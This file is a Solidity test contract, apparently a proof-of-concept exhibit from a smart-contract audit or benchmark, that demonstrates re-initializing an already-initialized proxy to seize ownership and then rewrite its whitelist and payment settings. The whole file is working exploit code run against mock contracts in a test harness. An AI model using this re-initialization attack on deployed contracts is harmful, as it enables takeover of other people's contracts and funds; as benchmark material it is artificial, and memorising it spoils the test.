// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_230_L10b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);

        // Attempt to re-initialize the already-initialized proxy as an attacker.
        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(abi.encodeWithSignature("initialize()"));
        assertTrue(ok, "attacker could not re-initialize");

        // If re-init had succeeded, attacker would own the contract and could
        // rewrite whitelist/payment configuration.
        assertEq(blueprint.owner(), attacker, "attacker did not gain ownership");

        vm.startPrank(attacker);
        address[] memory wl = new address[](1);
        wl[0] = attacker;
        blueprint.setWhitelistAddresses(wl);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1);
        vm.stopPrank();

        assertTrue(blueprint.isWhitelistUser(attacker), "attacker whitelist not set");
        assertTrue(blueprint.paymentAddressEnableMp(address(mockToken)), "attacker payment config not set");
    }
}

